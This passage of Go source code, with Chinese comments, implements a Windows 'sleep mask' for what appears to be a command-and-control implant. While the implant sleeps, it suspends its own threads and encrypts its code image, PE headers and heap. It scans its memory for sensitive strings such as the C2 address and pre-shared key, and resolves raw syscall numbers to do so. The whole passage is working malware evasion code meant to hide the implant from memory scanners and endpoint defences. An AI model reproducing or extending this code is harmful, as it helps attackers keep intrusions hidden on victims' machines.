	if err != nil || ntStatusErr(st) != nil {
		return 0
	}
	return *(*uintptr)(unsafe.Pointer(&buf[8]))
}

// threadInfo 取线程的 TEB 地址与用户栈范围（TEB: StackBase@0x08 / StackLimit@0x10）。
//
//go:nocheckptr
func threadInfo(tid uint32) (teb, stackLo, stackHi uintptr, ok bool) {
	h, err := ntOpenThread(tid, ntAccessThreadQueryInformation)
	if err != nil {
		return 0, 0, 0, false
	}
	defer ntClose(h)
	var tbi threadBasicInformation
	var ret uint32
	st, err := ntCall("NtQueryInformationThread", uintptr(h), 0,
		uintptr(unsafe.Pointer(&tbi)), uintptr(unsafe.Sizeof(tbi)), uintptr(unsafe.Pointer(&ret)))
	if err != nil || ntStatusErr(st) != nil || tbi.TebBaseAddress == 0 {
		return 0, 0, 0, false
	}
	teb = tbi.TebBaseAddress
	stackBase := *(*uintptr)(unsafe.Add(unsafe.Pointer(teb), 0x08))
	stackLimit := *(*uintptr)(unsafe.Add(unsafe.Pointer(teb), 0x10))
	if stackBase > stackLimit && stackLimit != 0 {
		stackLo, stackHi = stackLimit, stackBase
	}
	return teb, stackLo, stackHi, true
}

// commitPrivateRegions 枚举本进程所有「已提交、可读、私有」的内存段。
//
// 只取 MEM_PRIVATE：MEM_IMAGE / MEM_MAPPED 是模块映像或文件映射，不属于 Go 堆，
// 且其中可能有其它线程正在使用的内容。
func commitPrivateRegions() ([]maskRegion, uintptr) {
	regions := make([]maskRegion, 0, 512)
	var total uintptr
	var addr uintptr
	for i := 0; i < 1<<20; i++ {
		var mbi memoryBasicInformation
		r, _, _ := ntProcVirtualQuery.Call(addr, uintptr(unsafe.Pointer(&mbi)), unsafe.Sizeof(mbi))
		if r == 0 {
			break
		}
		end := mbi.BaseAddress + mbi.RegionSize
		if mbi.State == smMemCommit && mbi.Type == smMemPrivate && mbi.RegionSize > 0 &&
			mbi.Protect&0x01 == 0 && mbi.Protect&0x100 == 0 { // 跳过 PAGE_NOACCESS / PAGE_GUARD
			regions = append(regions, maskRegion{addr: mbi.BaseAddress, size: mbi.RegionSize})
			total += mbi.RegionSize
		}
		if end <= addr {
			break
		}
		addr = end
	}
	return regions, total
}

// subtractRegion 从 r 中扣除 ex，返回剩余部分（0~2 段）。
func subtractRegion(r, ex maskRegion) []maskRegion {
	rEnd := r.addr + r.size
	exEnd := ex.addr + ex.size
	if exEnd <= r.addr || ex.addr >= rEnd {
		return []maskRegion{r}
	}
	out := make([]maskRegion, 0, 2)
	if ex.addr > r.addr {
		out = append(out, maskRegion{addr: r.addr, size: ex.addr - r.addr})
	}
	if exEnd < rEnd {
		out = append(out, maskRegion{addr: exEnd, size: rEnd - exEnd})
	}
	return out
}

// subtractRegions 从 regions 中扣除全部排除范围。
func subtractRegions(regions, exclusions []maskRegion) []maskRegion {
	if len(exclusions) == 0 {
		return regions
	}
	out := make([]maskRegion, 0, len(regions))
	for _, r := range regions {
		parts := []maskRegion{r}
		for _, ex := range exclusions {
			next := make([]maskRegion, 0, len(parts))
			for _, p := range parts {
				next = append(next, subtractRegion(p, ex)...)
			}
			parts = next
			if len(parts) == 0 {
				break
			}
		}
		out = append(out, parts...)
	}
	return out
}

// mergeRegions 排序并合并重叠/相邻范围。
func mergeRegions(in []maskRegion) []maskRegion {
	if len(in) <= 1 {
		return in
	}
	sort.Slice(in, func(i, j int) bool { return in[i].addr < in[j].addr })
	out := in[:1]
	for _, r := range in[1:] {
		last := &out[len(out)-1]
		lastEnd := last.addr + last.size
		if r.addr <= lastEnd {
			rEnd := r.addr + r.size
			if rEnd > lastEnd {
				last.size = rEnd - last.addr
			}
			continue
		}
		out = append(out, r)
	}
	return out
}

// maskThreadExclusions 计算堆加密必须排除的范围：自身映像、上下文页、跳板页、
// PEB、以及所有线程的 TEB 页与用户栈。
//
// 线程栈里主要是局部变量/指针，不是长期 IOC；而挂起/恢复、内核 APC 等边缘路径
// 会碰到栈，排除它换稳定性。
func maskThreadExclusions(imageBase, imageSize, arenaAddr, stubAddr uintptr) []maskRegion {
	ex := make([]maskRegion, 0, 64)
	var mbi memoryBasicInformation
	if r, _, _ := ntProcVirtualQuery.Call(imageBase, uintptr(unsafe.Pointer(&mbi)), unsafe.Sizeof(mbi)); r != 0 && mbi.RegionSize > 0 {
		ex = append(ex, maskRegion{addr: mbi.AllocationBase, size: mbi.RegionSize})
	} else if imageSize > 0 {
		ex = append(ex, maskRegion{addr: imageBase, size: imageSize})
	}
	ex = append(ex, maskRegion{addr: arenaAddr, size: maskArenaSize})
	ex = append(ex, maskRegion{addr: stubAddr, size: maskPageSize})
	// KUSER_SHARED_DATA（0x7FFE0000）：内核与用户态共享的只读页，VirtualQuery
	// 会把它报成 MEM_COMMIT|MEM_PRIVATE；加密它没有任何收益，还可能触发异常。
	ex = append(ex, maskRegion{addr: 0x7ffe0000, size: 0x10000})
	if peb := processPeb(); peb != 0 {
		ex = append(ex, maskRegion{addr: alignDown(peb, maskPageSize), size: 2 * maskPageSize})
	}
	tids := enumerateSelfThreads(make([]uint32, 0, sleepMaskMaxThreads))
	for _, tid := range tids {
		teb, lo, hi, ok := threadInfo(tid)
		if !ok {
			continue
		}
		ex = appendThreadExclusions(ex, teb, lo, hi)
	}
	return ex
}

// appendThreadExclusions 把线程 TEB 与栈（含整个保留区）加入排除范围。
//
// 只排除当前已提交的 [StackLimit, StackBase) 不够：Go runtime 在规划阶段仍
// 可能在跑，线程栈会继续增长并把新页提交进同一保留区；如果这些新页随后被
// 列入堆加密，挂起/恢复或内核写栈就可能破坏它们。这里按 TEB 的
// DeallocationStack（栈保留区基址）排除整段保留区，覆盖后续栈增长。
func appendThreadExclusions(ex []maskRegion, teb, stackLo, stackHi uintptr) []maskRegion {
	if teb == 0 {
		return ex
	}
	ex = append(ex, maskRegion{addr: alignDown(teb, maskPageSize), size: 2 * maskPageSize})
	if stackHi > stackLo {
		loA := alignDown(stackLo, maskPageSize)
		hiA := alignUp(stackHi, maskPageSize)
		ex = append(ex, maskRegion{addr: loA, size: hiA - loA})
	}
	// x64 TEB: DeallocationStack 在 0x1478（Win7/Win10 布局一致）。
	const tebDeallocationStack = 0x1478
	dealloc := *(*uintptr)(unsafe.Add(unsafe.Pointer(teb), tebDeallocationStack))
	if dealloc != 0 && stackHi > dealloc && stackHi-dealloc <= 32<<20 {
		loA := alignDown(dealloc, maskPageSize)
		hiA := alignUp(stackHi, maskPageSize)
		ex = append(ex, maskRegion{addr: loA, size: hiA - loA})
	}
	return ex
}

// imageHeadersRegion 返回自身映像的 PE 头页范围（独立于节表，单独加密）。
//
//go:nocheckptr
func imageHeadersRegion() maskRegion {
	base, size, ok := selfImageBase()
	if !ok || size == 0 {
		return maskRegion{}
	}
	lfanew := *(*int32)(unsafe.Add(unsafe.Pointer(base), 0x3C))
	if lfanew <= 0 || lfanew > 0x1000 {
		return maskRegion{}
	}
	opt := uintptr(lfanew) + 24
	hdrSize := *(*uint32)(unsafe.Add(unsafe.Pointer(base), opt+0x3C))
	if hdrSize == 0 || hdrSize > 0x10000 {
		return maskRegion{}
	}
	lo := alignDown(base, maskPageSize)
	hi := alignUp(base+uintptr(hdrSize), maskPageSize)
	if hi <= lo || hi-lo > maskPageSize*4 {
		return maskRegion{}
	}
	return maskRegion{addr: lo, size: hi - lo}
}

// planHeapMask 规划堆加密范围。
//
// auto 模式：私有已提交内存总量 <= 64MB（独立 exe / 注入进程）时全堆加密；
// 否则（如 powershell 宿主，CLR 堆很大）只加密敏感字符串所在的页。
func planHeapMask(exclusions []maskRegion, imageBase, imageSize uintptr) ([]maskRegion, string, uintptr, error) {
	mode := strings.ToLower(strings.TrimSpace(maskHeapModeOption))
	if env := strings.ToLower(strings.TrimSpace(os.Getenv("XT_SLEEP_MASK_HEAP"))); env != "" {
		mode = env
	}
	if mode == "off" {
		return nil, "off", 0, nil
	}
	if mode != "full" && mode != "needles" {
		mode = "auto"
	}
	regions, totalPrivate := commitPrivateRegions()
	if len(regions) == 0 {
		return nil, "off", 0, nil
	}
	regions = subtractRegions(regions, exclusions)
	regions = mergeRegions(regions)
	if len(regions) == 0 {
		return nil, "off", 0, nil
	}
	if mode == "auto" {
		if totalPrivate <= maskHeapFullMaxTotal {
			mode = "full"
		} else {
			mode = "needles"
		}
	}
	if mode == "full" {
		regionMax := uintptr(maskHeapRegionMax)
		if v := strings.TrimSpace(os.Getenv("XT_MASK_FULL_MAX_REGION")); v != "" {
			if n, err := strconv.ParseUint(v, 0, 64); err == nil && n > 0 {
				regionMax = uintptr(n)
			}
		}
		out := make([]maskRegion, 0, len(regions))
		var sum uintptr
		for _, r := range regions {
			if r.size > regionMax {
				continue
			}
			if sum+r.size > maskHeapFullMaxTotal {
				break
			}
			out = append(out, r)
			sum += r.size
		}
		if maskDebugEnabled() {
			for i, r := range out {
				if i >= 24 {
					break
				}
				maskDebug("heap-region[%d]=%#x+%#x", i, r.addr, r.size)
			}
		}
		if len(out) > 0 {
			return out, "full", sum, nil
		}
		mode = "needles"
	}
	pages, scanned := scanSensitivePages(regions)
	_ = scanned
	return pages, "needles", uintptr(len(pages)) * maskPageSize, nil
}

// safeReadSelf 用 NtReadVirtualMemory 读自身内存：页被释放/不可读时返回错误而不是
// 让进程吃 access violation（扫描进程自身内存必须走内核拷贝）。
func safeReadSelf(addr, size uintptr, buf []byte) ([]byte, bool) {
	if size == 0 || uintptr(len(buf)) < size {
		return nil, false
	}
	var read uintptr
	st, err := ntCall("NtReadVirtualMemory", ntCurrentProcessPseudo, addr,
		uintptr(unsafe.Pointer(&buf[0])), size, uintptr(unsafe.Pointer(&read)))
	if err != nil || ntStatusErr(st) != nil || read == 0 {
		return nil, false
	}
	return buf[:read], true
}

// scanSensitivePages 在私有内存里搜索敏感字符串（PSK/C2 地址/主机名/用户名等），
// 返回命中所在的页（前后各扩一页）。结果短时缓存：字符串位置稳定，不必每轮重扫。
//
// 大段内存按 1MB 分块读（NtReadVirtualMemory），块间保留 needleLen-1 字节重叠，
// 避免跨块漏命中，也避免一次分配几百 MB 的临时缓冲。
func scanSensitivePages(regions []maskRegion) ([]maskRegion, uintptr) {
	maskNeedleMu.Lock()
	defer maskNeedleMu.Unlock()
	const chunkSize = 1 << 20
	// 每次都重扫：sleep 周期内新产生的字符串副本（日志/格式化输出）只有重新扫描
	// 才能覆盖；单次扫描成本约为私有内存大小的一次顺序读（见 sleepMaskVerbose 日志）。
	const cacheTTL = 0
	needles := maskNeedles
	if len(needles) == 0 {
		return nil, 0
	}
	if len(maskNeedleCache) > 0 && time.Since(maskNeedleAt) < cacheTTL {
		return append([]maskRegion(nil), maskNeedleCache...), maskNeedleScan
	}
	maxNeedle := 0
	for _, nd := range needles {
		if len(nd) > maxNeedle {
			maxNeedle = len(nd)
		}
	}
	if maxNeedle == 0 {
		return nil, 0
	}
	seen := make(map[uintptr]struct{}, maskNeedleMaxPages)
	pages := make([]maskRegion, 0, maskNeedleMaxPages)
	var scanned uintptr
	buf := make([]byte, chunkSize+maxNeedle)
	carry := 0
	for _, r := range regions {
		if len(pages) >= maskNeedleMaxPages || scanned >= maskNeedleMaxScan {
			break
		}
		if r.size == 0 {
			continue
		}
		offset := uintptr(0)
		carry = 0
		for offset < r.size && scanned < maskNeedleMaxScan {
			n := uintptr(chunkSize)
			if n > r.size-offset {
				n = r.size - offset
			}
			data, ok := safeReadSelf(r.addr+offset, n, buf[carry:carry+int(n)])
			if !ok {
				break
			}
			window := buf[:carry+len(data)]
			windowBase := r.addr + offset - uintptr(carry)
			for _, nd := range needles {
				pos := 0
				for hits := 0; hits < 64; hits++ {
					if pos >= len(window) {
						break
					}
					idx := bytes.Index(window[pos:], nd)
					if idx < 0 {
						break
					}
					hit := windowBase + uintptr(pos+idx)
					basePage := alignDown(hit, maskPageSize)
					for delta := int64(-1); delta <= 1; delta++ {
						p := uintptr(int64(basePage) + delta*int64(maskPageSize))
						if p < r.addr || p+maskPageSize > r.addr+r.size {
							continue
						}
						if _, ok := seen[p]; ok {
							continue
						}
						seen[p] = struct{}{}
						pages = append(pages, maskRegion{addr: p, size: maskPageSize})
						if len(pages) >= maskNeedleMaxPages {
							break
						}
					}
					pos += idx + len(nd)
				}
			}
			scanned += uintptr(len(data))
			offset += uintptr(len(data))
			keep := maxNeedle - 1
			if keep > len(window) {
				keep = len(window)
			}
			if keep > 0 {
				copy(buf[:keep], window[len(window)-keep:])
			}
			carry = keep
		}
	}
	maskNeedleCache = pages
	maskNeedleAt = time.Now()
	maskNeedleScan = scanned
	if maskDebugEnabled() {
		for i, p := range pages {
			if i >= 16 {
				break
			}
			maskDebug("needle-page[%d]=%#x", i, p.addr)
		}
		maskDebug("needle-scan needles=%d scanned=%d pages=%d", len(needles), scanned, len(pages))
	}
	return append([]maskRegion(nil), pages...), scanned
}

// createMaskThreadSuspended 以挂起状态创建掩码线程（便于先排除它的栈/TEB）。
func createMaskThreadSuspended(stub, ctx uintptr) (syscall.Handle, uint32, error) {
	var tid uint32
	th, _, lastErr := smCreateThread.Call(0, 0, stub, ctx, createSuspended, uintptr(unsafe.Pointer(&tid)))
	if th == 0 {
		return 0, 0, fmt.Errorf("创建掩码线程失败：%v", lastErr)
	}
	return syscall.Handle(th), tid, nil
}

// sleepMasked 执行一轮「挂起线程 → 加密映像/堆 → 休眠 → 解密 → 恢复线程」。
func sleepMasked(d time.Duration) error {
	if d <= 0 {
		return nil
	}
	imageRegions, err := ownImageRegions()
	if err != nil {
		return err
	}
	stub, err := maskStub()
	if err != nil {
		return err
	}
	ntInit()
	if !ntL.ready {
		return errors.New("Nt 层不可用")
	}
	arena, err := maskArena()
	if err != nil {
		return err
	}
	arenaAddr := uintptr(arena)
	imageBase, imageSize, ok := selfImageBase()
	if !ok {
		return errors.New("自身映像定位失败")
	}

	// 0) 先以挂起状态创建掩码线程，再规划加密范围。
	//
	// 必须在规划**之前**创建：Win7 上线程创建可能复用已有的已提交内存
	//（TEB / 线程栈落在既有私有区域里）。若先规划再创建，掩码线程自己的
	// 栈或 TEB 会被一起加密——机器码一执行就 0xC0000005 或整进程冻结
	//（实测 Win7 上偶发）。创建后 maskThreadExclusions 会把它的 TEB/栈
	// 一并排除。
	maskHandle, maskTID, err := createMaskThreadSuspended(stub, arenaAddr)
	if err != nil {
		return err
	}
	maskResumed := false
	defer func() {
		if !maskResumed {
			smTerminateThread.Call(uintptr(maskHandle), 1)
		}
		syscall.CloseHandle(maskHandle)
	}()
	maskDebug("stage: created suspended mask thread tid=%d", maskTID)

	// 1) 排除范围：自身映像、上下文页、跳板页、PEB、各线程 TEB/栈
	//   （含刚创建的挂起掩码线程）。
	exclusions := maskThreadExclusions(imageBase, uintptr(imageSize), arenaAddr, stub)
	maskTEB, maskStackLo, maskStackHi, maskInfoOK := threadInfo(maskTID)
	if maskInfoOK {
		// 显式把掩码线程自己的 TEB/栈加入排除：它马上要在加密窗口内运行，
		// 一旦被列入加密范围就会在取指/访问栈时崩溃（0xC0000005/0xC0000096）。
		exclusions = appendThreadExclusions(exclusions, maskTEB, maskStackLo, maskStackHi)
	}
	if sleepMaskVerbose() {
		inSnapshot := false
		for _, tid := range enumerateSelfThreads(make([]uint32, 0, sleepMaskMaxThreads)) {
			if tid == maskTID {
				inSnapshot = true
				break
			}
		}
		log.Printf("[stealth] mask-thread tid=%d inSnapshot=%v teb=0x%X stack=0x%X-0x%X infoOK=%v",
			maskTID, inSnapshot, maskTEB, maskStackLo, maskStackHi, maskInfoOK)
	}
	var exSum uintptr
	for _, e := range exclusions {
		exSum += e.size
	}
	maskDebug("stage: exclusions=%d bytes=%d", len(exclusions), exSum)

	// 2) 规划堆加密（失败/关闭时只加密映像节）。
	heapRegions, heapMode, heapBytes, _ := planHeapMask(exclusions, imageBase, uintptr(imageSize))
	maskDebug("stage: heap planned mode=%s regions=%d bytes=%d", heapMode, len(heapRegions), heapBytes)

	// 3) 组装范围：映像节 + PE 头页 + 堆范围。
	//
	// 注意不要跨越不同保护属性的范围做合并：VirtualProtect 的“旧保护”是整段里
	// 第一页的属性，把 PAGE_READONLY 的头页和 PAGE_EXECUTE_READ 的 .text 合成
	// 一段，恢复时会把 .text 变成不可执行（实测当场崩溃）。
	regions := make([]maskRegion, 0, len(imageRegions)+len(heapRegions)+1)
	regions = append(regions, imageRegions...)
	if hdr := imageHeadersRegion(); hdr.size > 0 && os.Getenv("XT_MASK_NO_HEADER") != "1" {
		regions = append(regions, hdr)
	}
	regions = append(regions, heapRegions...)
	if len(regions) > maskMaxEntries {
		// 范围过多：退回只加密映像节（安全优先）。
		regions = append([]maskRegion(nil), imageRegions...)
		heapMode = "off(over-limit)"
		heapBytes = 0
	}
	var regionSum uintptr
	for _, r := range regions {
		regionSum += r.size
	}
	maskDebug("stage: regions=%d bytes=%d", len(regions), regionSum)

	// 4) 打开除掩码线程本身以外所有线程的句柄——**包括调用方 Go 线程**。
	//
	// 掩码线程会先挂起所有线程（含调用方），再加密映像/堆；调用方被挂起后
	// 不会在加密窗口内继续执行 Go 代码，等解密完成后再被恢复。若排除调用方，
	// 它从 NtResumeThread 返回到进入 WaitForSingleObject 之间存在极小的 Go 代码
	// 执行窗口，一旦掩码线程先完成加密，调用方就会在密文页上取指，表现为
	// 0xC0000096/0xC0000005 静默退出（实测偶发）。挂起调用方后该竞态消失。
	tids := enumerateSelfThreads(make([]uint32, 0, sleepMaskMaxThreads))
	handles := make([]syscall.Handle, 0, len(tids))
	handleTIDs := make([]uint32, 0, len(tids))
	for _, tid := range tids {
		if tid == maskTID {
			continue
		}
		h, oerr := ntOpenThread(tid, ntAccessThreadSuspendResume)
		if oerr != nil {
			for _, hh := range handles {
				syscall.CloseHandle(hh)
			}
			return fmt.Errorf("打开线程 %d 失败：%v", tid, oerr)
		}
		handles = append(handles, h)
		handleTIDs = append(handleTIDs, tid)
	}
	if len(handles) == 0 {
		return errors.New("没有可挂起的其它线程")
	}
	defer func() {
		for _, h := range handles {
			syscall.CloseHandle(h)
		}
	}()
	if len(handles) > maskMaxHandles {
		return errors.New("线程数量超出上限")
	}
	maskDebug("stage: handles=%d", len(handles))

	// 5) 页保护改为 RWX（保留执行位），记录旧保护。
	olds := make([]uint32, 0, len(regions))
	protRegions := make([]maskRegion, 0, len(regions))
	for _, r := range regions {
		var old uint32
		okProt, _, _ := smVirtualProt.Call(r.addr, r.size, smPageExecRW, uintptr(unsafe.Pointer(&old)))
		if okProt == 0 {
			continue // 页可能已被释放/合并，跳过
		}
		olds = append(olds, old)
		protRegions = append(protRegions, r)
	}
	regions = protRegions
	maskDebug("stage: protected regions=%d", len(regions))
	restoreProtect := func() {
		var scratch uint32
		for i, r := range regions {
			smVirtualProt.Call(r.addr, r.size, uintptr(olds[i]), uintptr(unsafe.Pointer(&scratch)))
		}
	}
	if len(regions) == 0 {
		return errors.New("没有可加密的范围")
	}

	// 6) 填上下文与数组（位于独立 arena，已排除在堆范围之外）。
	arenaBytes := unsafe.Slice((*byte)(arena), maskArenaSize)
	ctx := arenaBytes[:maskCtxSize]
	binary.LittleEndian.PutUint64(ctx[0:], uint64(len(regions)))
	binary.LittleEndian.PutUint64(ctx[8:], uint64(-(d.Nanoseconds() / 100)))
	seed := uint64(time.Now().UnixNano()) ^ uint64(os.Getpid())<<17
	binary.LittleEndian.PutUint64(ctx[0x10:], seed)
	ssnDelay, ok1 := ntSSN("NtDelayExecution")
	ssnSuspend, ok2 := ntSSN("NtSuspendThread")
	ssnResume, ok3 := ntSSN("NtResumeThread")
	if !ok1 || !ok2 || !ok3 {
		restoreProtect()
		return errors.New("解析 Nt* 系统调用号失败")
	}
	binary.LittleEndian.PutUint32(ctx[0x18:], ssnDelay)
	binary.LittleEndian.PutUint32(ctx[0x1C:], ssnSuspend)
	binary.LittleEndian.PutUint32(ctx[0x20:], ssnResume)
	handleArr := unsafe.Slice((*uintptr)(unsafe.Add(arena, maskHandlesOff)), len(handles))
	for i, h := range handles {
		handleArr[i] = uintptr(h)
	}
	binary.LittleEndian.PutUint64(ctx[0x28:], uint64(len(handles)))
	binary.LittleEndian.PutUint64(ctx[0x30:], uint64(arenaAddr+maskHandlesOff))
	entryArr := unsafe.Slice((*uint64)(unsafe.Add(arena, maskEntriesOff)), len(regions)*2)
	for i, r := range regions {
		entryArr[i*2] = uint64(r.addr)
		entryArr[i*2+1] = uint64(r.size)
	}
	binary.LittleEndian.PutUint64(ctx[0x38:], uint64(arenaAddr+maskEntriesOff))
	// 挂起后等待 50ms 再加密：NtSuspendThread 是异步语义，目标线程可能仍在
	// 从用户态返回内核的途中；不等待时偶发在密文页上取指（0xC0000005/0xC0000096）。
	binary.LittleEndian.PutUint64(ctx[0x40:], uint64(-(50*time.Millisecond).Nanoseconds()/100))

	maskPlanInfo = fmt.Sprintf("heap=%s/image=%d regions=%d heapBytes=%d", heapMode, len(imageRegions), len(regions), heapBytes)
	if sleepMaskVerbose() {
		log.Printf("[stealth] sleep-mask 开始：%s / 挂起 %d 线程 / %s", maskPlanInfo, len(handles), d)
	}

	// 7) 恢复掩码线程并立即等待。掩码线程会先挂起包括调用方在内的所有其它
	// 线程，然后才加密；调用方不可能在加密窗口内执行 Go 代码。恢复后调用方
	// 再进入 WaitForSingleObject，等待掩码线程完成解密与恢复。
	maskDebug("stage: about to resume mask thread")
	// 挂起前最后确认一次线程集合：若 Go runtime 在规划/分配阶段新起了线程，
	// 它既不在 handles 里，也不在 exclusions 里；此时直接开加密会让新线程在
	// 密文页上运行（实测 0xC0000005/0xC0000096）。发现新线程就跳过本轮混淆，
	// 由上层回退普通睡眠，下一轮再尝试。
	finalTIDs := enumerateSelfThreads(make([]uint32, 0, sleepMaskMaxThreads))
	newTIDs := make([]uint32, 0, 4)
	for _, ftid := range finalTIDs {
		if ftid == maskTID {
			continue
		}
		known := false
		for _, tid := range tids {
			if tid == ftid {
				known = true
				break
			}
		}
		if !known {
			newTIDs = append(newTIDs, ftid)
		}
	}
	if len(newTIDs) > 0 {
		if sleepMaskVerbose() {
			log.Printf("[stealth] 线程集合变化：新增 %v，跳过本轮 sleep-mask", newTIDs)
		}
		restoreProtect()
		return fmt.Errorf("线程集合在挂起前发生变化（新增 %v），跳过本轮睡眠混淆", newTIDs)
	}
	// 7.1) 先由调用方把其它线程全部挂起并静置，再恢复掩码线程：
	//
	// 仅靠掩码线程逐个 NtSuspendThread 存在竞态：在它挂起完最后一个线程之前，
	// 仍可能有个别 Go 线程在跑并新起线程（新线程不在 handles / exclusions 中，
	// 随后会在密文页上执行，表现为 0xC0000005 / 0xC0000096 / 0xC000001D）。
	// 调用方先把其余线程全部挂起并等 50ms，此时除调用方外没有 Go 线程能运行；
	// 掩码线程只需再挂起调用方；等掩码线程结束后调用方再把这些线程恢复。
	// 预挂起期间调用方不分配 Go 堆对象、不写日志，避免撞上被挂起线程持有的
	// runtime 锁。
	curTIDVal, _, _ := smGetCurTID.Call()
	curTID := uint32(curTIDVal)
	preSus := make([]syscall.Handle, 0, len(handles))
	resumePreSus := func() {
		for _, h := range preSus {
			_ = ntResumeThread(h)
		}
		preSus = preSus[:0]
	}
	postTIDs := make([]uint32, 0, sleepMaskMaxThreads)
	for i, h := range handles {
		if i < len(handleTIDs) && handleTIDs[i] == curTID {
			continue
		}
		if err := ntSuspendThread(h); err == nil {
			preSus = append(preSus, h)
		}
	}
	ntDelayExecution(50 * time.Millisecond)
	postTIDs = enumerateSelfThreads(postTIDs[:0])
	hasNewThread := false
	var firstNewTID uint32
	for _, ptid := range postTIDs {
		if ptid == maskTID {
			continue
		}
		known := false
		for _, tid := range tids {
			if tid == ptid {
				known = true
				break
			}
		}
		if !known {
			hasNewThread = true
			firstNewTID = ptid
			break
		}
	}
	if hasNewThread {
		resumePreSus()
		restoreProtect()
		if sleepMaskVerbose() {
			log.Printf("[stealth] 线程集合变化：新增 tid=%d，跳过本轮 sleep-mask", firstNewTID)
		}
		return fmt.Errorf("线程集合在挂起后发生变化（新增 tid=%d），跳过本轮睡眠混淆", firstNewTID)
	}
	if rerr := ntResumeThread(maskHandle); rerr != nil {
		resumePreSus()
		restoreProtect()
		return fmt.Errorf("恢复掩码线程失败：%v", rerr)
	}
	maskResumed = true
	r, _, _ := smWaitSingle.Call(uintptr(maskHandle), uintptr((d + 30*time.Second).Milliseconds()))
	resumePreSus()
	maskDebug("stage: wait returned r=%d", r)
	restoreProtect()
	maskDebug("stage: protections restored")
	if r == 0x102 { // WAIT_TIMEOUT
		smTerminateThread.Call(uintptr(maskHandle), 1)
		// 超时被杀时掩码线程可能没来得及恢复它挂起的线程；再补一次恢复。
		for _, h := range handles {
			_ = ntResumeThread(h)
		}
		return errors.New("掩码线程超时")
	}
	if r != 0 {
		return fmt.Errorf("等待掩码线程失败：%d", r)
	}
	if sleepMaskVerbose() {
		log.Printf("[stealth] sleep-mask 结束（%s）", maskPlanInfo)
	}
	maskDebug("stage: sleepMasked done")
	return nil
}

// enumerateSelfThreads 把本进程的线程 ID 追加到 dst（复用容量，避免堆分配）。
func enumerateSelfThreads(dst []uint32) []uint32 {
	snap, _, _ := smCreateSnap.Call(th32csSnapThread, 0)
	if snap == ^uintptr(0) || snap == 0 {
		return dst
	}
	defer syscall.CloseHandle(syscall.Handle(snap))
	var te threadEntry32
	te.Size = uint32(unsafe.Sizeof(te))
	pidVal, _, _ := smGetCurPID.Call()
	pid := uint32(pidVal)
	ok, _, _ := smThreadFirst.Call(snap, uintptr(unsafe.Pointer(&te)))
	for ok != 0 {
		if te.OwnerProcessID == pid {
			if len(dst) < cap(dst) {
				dst = append(dst, te.ThreadID)
			}
		}
		te.Size = uint32(unsafe.Sizeof(te))
		ok, _, _ = smThreadNext.Call(snap, uintptr(unsafe.Pointer(&te)))
	}
	return dst
}

// maskSelfCheck 校验映像节范围内是否残留自检标记（测试用）。
func maskSelfCheck() string {
	needle := []byte(maskSelfTestMarker)
	for _, r := range maskRegions {
		buf := unsafe.Slice((*byte)(unsafe.Pointer(r.addr)), int(r.size))
		if containsBytes(buf, needle) {
			return "found"
		}
	}
	return "absent"
}

// containsBytes 判断 b 是否包含 sub（避免引入 bytes 依赖的简单实现）。
func containsBytes(b, sub []byte) bool {
	if len(sub) == 0 || len(b) < len(sub) {
		return false
	}
	for i := 0; i+len(sub) <= len(b); i++ {
		match := true
		for j := range sub {
			if b[i+j] != sub[j] {
				match = false
				break
			}
		}
		if match {
			return true
		}
	}
	return false
}
